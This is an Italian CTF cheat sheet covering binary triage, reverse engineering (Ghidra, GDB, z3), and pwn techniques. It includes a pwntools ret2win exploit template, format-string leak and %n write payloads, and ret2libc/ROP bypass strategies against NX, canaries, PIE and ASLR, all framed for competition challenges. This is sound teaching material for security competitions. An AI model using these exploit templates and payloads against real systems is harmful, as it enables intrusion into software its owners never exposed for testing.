---
tags:
  - pwn
  - reverse-engineering
  - pwntools
  - ghidra
  - gdb
  - z3
---

# ⚙️ Binary – Reverse Engineering & Pwn

← Torna a [[00_INDEX_GARA]]

> [!info] Quando aprire questo file
> Hai un **eseguibile ELF / `.exe`**, un **servizio `nc host port`**, un file **`.pyc` / `.jar` / `.apk` / `.NET`**, o devi risolvere vincoli matematici con **`z3`**.

**Mappa rapida:** [[#1. Triage Iniziale su qualsiasi Binario]] · [[#2. Reverse Engineering (Ghidra, GDB, Python/Java/.NET)]] · [[#3. Binary Exploitation (Pwn)]]

| Cosa ti chiede la challenge | Salta subito a |
| :--- | :--- |
| **Hai appena scaricato il binario (primi 30 secondi obbligatori)** | [[#1. Triage Iniziale su qualsiasi Binario]] |
| **Capire algoritmo / password / vincoli dentro ELF, `.exe`, `.pyc`, `.jar`, `.NET`** | [[#2. Reverse Engineering (Ghidra, GDB, Python/Java/.NET)]] |
| **Servizio remoto `nc host porta` con input/buffer/printf da sfruttare** | [[#3. Binary Exploitation (Pwn)]] |

---

## 1. Triage Iniziale su qualsiasi Binario

```bash
file ./chall
checksec --file=./chall                # Verifica NX, Canary, PIE, RELRO
strings ./chall | grep -iE "flag|win|ccit|sh"
nm ./chall                             # Simboli (se non stripped)
ltrace ./chall                         # Chiamate a libreria (spesso rivela strcmp!)
strace ./chall                         # Syscall (open, read, write...)
```

---

## 2. Reverse Engineering (Ghidra, GDB, Python/Java/.NET)

### Ghidra (Analisi Statica)
1. Apri **Defined Strings** → cerca messaggi chiave (`"Correct"`, `"Flag"`, `"Access denied"`, `"Try again"`) → segui gli **XREF** per saltare subito alla funzione di controllo.
2. Rinomina subito variabili (`L`) e parametri appena capisci cosa fanno (`input`, `key`, `len`).
3. Cerca costanti sospette (`0x5a`, S-box, array di byte confrontati uno a uno).

### GDB / `pwndbg` (Analisi Dinamica)
- `info functions` → lista funzioni (se non stripped).
- `b *0x401234` → breakpoint prima del confronto o del salto `je`/`jne`.
- `x/s $rdi` / `x/s $rsi` → ispeziona gli argomenti di `strcmp` su x86_64.
- `set $eflags ^= (1 << 6)` (inverte Zero Flag) o `jump *<addr>` per bypassare un check al volo.
- **Comandi rapidi `pwndbg`:** `vmmap` (mappa memoria/permessi), `telescope $rsp 20` (stampa stack con dereferenziazione), `got` / `plt`, `search -s "/bin/sh"`, `cyclic 200` / `cyclic -l <val>`.

### Formati Non-Nativi
- **Python (`.pyc` / PyInstaller):** `python3 pyinstxtractor.py chall.exe` → decompila `.pyc` con `pycdc` / `uncompyle6` / `decompyle3` (o `dis.dis()`).
- **Java / Android:** `jadx-gui chall.jar` o `apktool`.
- **.NET / C#:** `dnSpy` o `AvaloniaILSpy`.

### Risolutore Automatico Vincoli (`z3-solver`)
```python
from z3 import *

s = Solver()
flag = [BitVec(f'f_{i}', 8) for i in range(20)]

for c in flag:
    s.add(c >= 0x20, c <= 0x7e)  # ASCII stampabile

# Esempio vincoli estratti dal decompilatore:
# s.add(flag[0] ^ flag[1] == 0x20)
# s.add(flag[2] + flag[3] == 150)

if s.check() == sat:
    m = s.model()
    print(bytes([m[c].as_long() for c in flag]))
```

---

## 3. Binary Exploitation (Pwn)

### Stack Buffer Overflow & Ret2Win (`pwntools`)
1. **Trova l'offset fino a RIP/EIP:**
   ```bash
   python3 -c "from pwn import *; print(cyclic(200).decode())" | ./chall
   # Dopo il crash in gdb leggi RSP/RIP o EIP, poi:
   # cyclic -l <valore_letto>
   ```
2. **Allineamento x86_64:** se il salto a `win()` crasha su `movaps` dentro `system()` / `printf()`, metti un gadget `ret;` prima di `win()` per riallineare RSP a 16 byte.

```python
from pwn import *

context.binary = elf = ELF('./chall')
context.log_level = 'info'

io = remote('chall.cyberchallenge.it', 12345) if args.REMOTE else process(elf.path)
# gdb.attach(io, 'b *main')

offset = 72
ret = ROP(elf).find_gadget(['ret'])[0]
payload = flat(b'A' * offset, ret, elf.sym['win'])

io.sendlineafter(b'> ', payload)
io.interactive()
```

### Format String (`printf(user_input)`)
- **Leak stack / Canary / PIE:** invia `%p.%p.%p.%p...` o `%10$p` (su x86_64 il canary è lungo 8 byte e termina sempre con `00`, es. `0x...00`).
- **Trova l'offset del tuo input:** invia `AAAAAAAA.%6$p.%7$p.%8$p...` finché non leggi `0x4141414141414141`.
- **Arbitrary Write (`%n`):** `payload = fmtstr_payload(offset, {elf.got['exit']: elf.sym['win']})`.

### Tabella Protezioni & Strategia di Bypass
| Protezione | Significato | Strategia tipica |
| :--- | :--- | :--- |
| **No NX** | Stack eseguibile | Inserisci shellcode sullo stack e salta al buffer (`jmp rsp`) |
| **NX abilitato** | Stack non eseguibile | **ROP** (`ROPgadget --binary ./chall`) o **Ret2Libc** (`system("/bin/sh")`) |
| **Canary** | Cookie random prima di RBP/RIP | Leak via Format String / off-by-one / bruteforce byte-per-byte su fork server |
| **PIE** | Indirizzi binario randomizzati | Leak di un return address sullo stack → sottrai offset per `elf.address` |
| **ASLR (remoto)** | Indirizzi `libc` randomizzati | Stage 1: leak GOT (`puts(elf.got['puts'])`) + ritorno a `main` → identifica libc (`libc.blukat.me`) → Stage 2: `ret` + `pop rdi; ret` + `"/bin/sh"` + `system` |

> [!tip] Ret2Libc Promemoria x86_64
> `u64(leak.ljust(8, b'\x00'))` → `libc.address = leaked - libc.sym['puts']` → `next(libc.search(b'/bin/sh'))`.

> [!warning] Integer Overflow / Signedness (controlla sempre nel codice C!)
> Verifica se indici o lunghezze `int` con segno sono controllati solo con `if (idx < MAX)` dimenticando `idx >= 0`, oppure se una somma `len + 1` può andare in wrap-around su `size_t`/32-bit.
